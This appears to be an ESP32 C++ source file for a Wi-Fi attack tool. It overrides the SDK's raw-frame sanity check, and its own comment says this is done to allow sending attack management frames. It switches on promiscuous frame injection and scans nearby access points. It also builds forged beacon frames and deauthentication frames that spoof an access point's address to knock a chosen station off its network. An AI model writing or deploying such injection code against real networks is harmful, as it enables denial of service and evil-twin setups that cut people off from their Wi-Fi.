// =============================================================================
//  WifiCommon.cpp
// =============================================================================
#include "WifiCommon.h"
#include <WiFi.h>
#include <cstring>
extern "C" {
  #include "esp_wifi.h"
}

// ---------------------------------------------------------------------------
// The IDF refuses to transmit malformed/attack management frames unless this
// internal sanity check is overridden. Providing our own definition makes the
// linker pick it instead of the SDK's, re-enabling raw injection.
// ---------------------------------------------------------------------------
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2,
                                                int32_t arg3) {
    return 0;
}

int WifiCtl::scan(ApInfo* out, int maxN, uint32_t /*perChannelMs*/) {
    WiFi.mode(WIFI_MODE_STA);
    WiFi.disconnect(false, true);
    delay(80);
    int n = WiFi.scanNetworks(/*async*/ false, /*hidden*/ true);
    if (n < 0) n = 0;
    int cnt = 0;
    for (int i = 0; i < n && cnt < maxN; ++i) {
        ApInfo& a = out[cnt];
        String s = WiFi.SSID(i);
        if (s.isEmpty()) s = "<hidden>";
        strncpy(a.ssid, s.c_str(), 32);
        a.ssid[32] = 0;
        const uint8_t* b = WiFi.BSSID(i);
        if (b) memcpy(a.bssid, b, 6); else memset(a.bssid, 0, 6);
        a.rssi    = WiFi.RSSI(i);
        a.channel = WiFi.channel(i);
        a.enc     = (uint8_t)WiFi.encryptionType(i);
        ++cnt;
    }
    WiFi.scanDelete();
    return cnt;
}

static bool s_active = false;

void WifiCtl::beginRaw(uint8_t channel) {
    WiFi.mode(WIFI_MODE_STA);
    esp_wifi_start();
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    s_active = true;
}

bool WifiCtl::isActive() { return s_active; }

void WifiCtl::setChannel(uint8_t channel) {
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
}

bool WifiCtl::send(const uint8_t* frame, int len) {
    return esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK;
}

void WifiCtl::stop() {
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_OFF);
    s_active = false;
}

int WifiCtl::buildBeacon(uint8_t* buf, const char* ssid, const uint8_t* src,
                         uint8_t ch) {
    int ssidLen = strlen(ssid);
    if (ssidLen > 32) ssidLen = 32;
    uint8_t* p = buf;

    static const uint8_t hdr[10] = {0x80, 0x00, 0x00, 0x00,
                                    0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
    memcpy(p, hdr, 10);           p += 10;
    memcpy(p, src, 6);            p += 6;   // source address
    memcpy(p, src, 6);            p += 6;   // BSSID == source
    *p++ = 0x00; *p++ = 0x00;              // sequence/frag

    memset(p, 0, 8);              p += 8;   // timestamp
    *p++ = 0x64; *p++ = 0x00;              // beacon interval
    *p++ = 0x31; *p++ = 0x04;              // capability info

    *p++ = 0x00; *p++ = (uint8_t)ssidLen;  // SSID element
    memcpy(p, ssid, ssidLen);     p += ssidLen;

    static const uint8_t rates[10] = {0x01, 0x08, 0x82, 0x84, 0x8b,
                                      0x96, 0x24, 0x30, 0x48, 0x6c};
    memcpy(p, rates, 10);         p += 10;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch;   // DS parameter (channel)
    return (int)(p - buf);
}

int WifiCtl::buildDeauth(uint8_t* buf, const uint8_t* ap, const uint8_t* station,
                         uint8_t reason) {
    uint8_t* p = buf;
    *p++ = 0xc0; *p++ = 0x00;              // type = deauth
    *p++ = 0x00; *p++ = 0x00;              // duration
    memcpy(p, station, 6);        p += 6;  // destination
    memcpy(p, ap, 6);             p += 6;  // source = AP
    memcpy(p, ap, 6);             p += 6;  // BSSID = AP
    *p++ = 0x00; *p++ = 0x00;              // sequence
    *p++ = reason; *p++ = 0x00;            // reason code
    return (int)(p - buf);
}

const char* WifiCtl::encName(uint8_t enc) {
    switch (enc) {
        case WIFI_AUTH_OPEN:            return "OPEN";
        case WIFI_AUTH_WEP:             return "WEP";
        case WIFI_AUTH_WPA_PSK:         return "WPA";
        case WIFI_AUTH_WPA2_PSK:        return "WPA2";
        case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/2";
        case WIFI_AUTH_WPA3_PSK:        return "WPA3";
        case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/3";
        default:                        return "?";
    }
}
